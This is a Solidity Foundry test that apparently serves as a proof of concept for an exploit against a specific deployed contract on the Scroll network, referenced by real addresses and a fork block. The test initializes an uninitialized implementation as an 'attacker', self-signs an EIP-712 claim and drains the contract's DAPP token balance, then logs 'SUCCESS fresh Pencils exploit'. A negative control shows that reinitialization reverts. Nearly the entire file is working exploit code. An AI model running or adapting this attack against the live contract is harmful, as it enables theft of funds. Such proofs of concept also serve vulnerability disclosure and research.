// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
interface IERC20P { function totalSupply() external view returns(uint256); function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function decimals() external view returns(uint8); }
interface IOldPenPad {
    struct UserAllocationData { address user; uint256 allocation; uint256 unlockAmount; uint256 expirationTime; bytes32 functionName; bytes32 activityName; bytes32 userDecision; address vaultAddress; }
    function initialize(address,address,address,address,address,uint256,uint256,uint256,uint256,address) external;
    function claim(UserAllocationData calldata data, bytes calldata signature, address signer) external;
    function penToken() external view returns(address);
    function paused() external view returns(bool);
    function totalValueLocked() external view returns(uint256);
    function stakedUserCount() external view returns(uint256);
}
contract FreshPencilsTest is Test {
    address constant OLD=0x5FC429110A64bC51b57Ca86dCE1714FD0fBec303;
    address constant DAPP=0xb0643F7b3e2E2F10FE4e38728a763eC05f4ADeC3;
    address constant WETH=0x5300000000000000000000000000000000000004;
    address constant IZI=0x9761Fab940DaC9CdC40ad83f1ad11a6377e0Bf09;
    bytes32 constant TYPEHASH=0xc7E5Fb273A920CF503500E9cDCf43c86Fe6957d85fa0c26b01b1d87b301f3218;
    bytes32 constant HASHED_NAME=0x362EaFAA410e28a0715a09616eC7c67e89839052e284967715bdb2514e38c8b8;
    bytes32 constant HASHED_VERSION=0xc89efDAA54C0F20C7aDF612882df0950f5a951637e0307cdcb4c672f298b8bc6;
    uint256 pk=0x7f15C3B9A84E2d6F1B0C9e4a2D7f8B6c3a1E5D9f2b7c4a8e1d6f3b9c2a5e7d41;
    address attacker;
    function setUp() public {
        vm.createSelectFork("https://scroll-rpc.publicnode.com", 37161384);
        attacker=vm.addr(pk);
    }
    function domain() internal view returns(bytes32){
        return keccak256(abi.encode(keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),HASHED_NAME,HASHED_VERSION,block.chainid,OLD));
    }
    function digestFor(IOldPenPad.UserAllocationData memory d) internal view returns(bytes32){
        bytes32 sh=keccak256(abi.encode(TYPEHASH,d.user,d.allocation,d.unlockAmount,d.expirationTime,d.functionName,d.activityName,d.userDecision,d.vaultAddress));
        return keccak256(abi.encodePacked(bytes2(0x1901),domain(),sh));
    }
    function test_fresh_uninitialized_claim() public {
        emit log_named_uint("fork block",block.number);
        uint256 bal0=IERC20P(DAPP).balanceOf(OLD);
        emit log_named_uint("DAPP at old impl before",bal0);
        require(bal0==662556280000000000000,"DAPP balance changed");
        require(IERC20P(DAPP).balanceOf(attacker)==0,"attacker bal not 0");
        require(!IOldPenPad(OLD).paused(),"paused");
        // 1. permissionless initialize
        vm.prank(attacker);
        IOldPenPad(OLD).initialize(attacker,attacker,attacker,attacker,attacker,1,1000,4000000000,0,DAPP);
        require(IOldPenPad(OLD).penToken()==DAPP,"penToken not DAPP");
        // 2. build claim data & digest for attacker
        IOldPenPad.UserAllocationData memory d=IOldPenPad.UserAllocationData({
            user: attacker, allocation: bal0, unlockAmount: 0, expirationTime: 9999999999,
            functionName: 0xB8b758361d5e84380eF1e632f89d8e76a8677dBc3f4b93a4f9d75d2a6048f312,
            activityName: 0xF0Af2647fD5e2c40950F022Ae3Ee616BAC796dE5ea6f3316e4c13c4d65ff8c9f,
            userDecision: bytes32(0), vaultAddress: address(1)
        });
        bytes32 dig=digestFor(d);
        emit log_named_bytes32("digest",dig);
        (uint8 v,bytes32 r,bytes32 s)=vm.sign(pk,dig);
        bytes memory sig=abi.encodePacked(r,s,v);
        vm.prank(attacker);
        IOldPenPad(OLD).claim(d,sig,attacker);
        require(IERC20P(DAPP).balanceOf(OLD)==0,"impl not drained");
        require(IERC20P(DAPP).balanceOf(attacker)==bal0,"attacker not paid");
        emit log_named_uint("attacker DAPP after",IERC20P(DAPP).balanceOf(attacker));
        emit log_named_uint("old impl DAPP after",IERC20P(DAPP).balanceOf(OLD));
        emit log_named_uint("DAPP totalSupply",IERC20P(DAPP).totalSupply());
        emit log_named_uint("izi DAPP balance",IERC20P(DAPP).balanceOf(IZI));
        emit log_named_uint("izi WETH balance",IERC20P(WETH).balanceOf(IZI));
        emit log_string("SUCCESS fresh Pencils exploit");
    }
    function test_negative_reinit_fails() public {
        vm.prank(attacker);
        IOldPenPad(OLD).initialize(attacker,attacker,attacker,attacker,attacker,1,1000,4000000000,0,DAPP);
        address other=address(0xBEEF);
        vm.prank(other);
        (bool ok,)=OLD.call(abi.encodeWithSignature("initialize(address,address,address,address,address,uint256,uint256,uint256,uint256,address)",other,other,other,other,other,1,1000,4000000000,0,DAPP));
        require(!ok,"reinit should fail");
        emit log_string("NEGATIVE CONTROL PASS: second initialize reverts");
    }
}
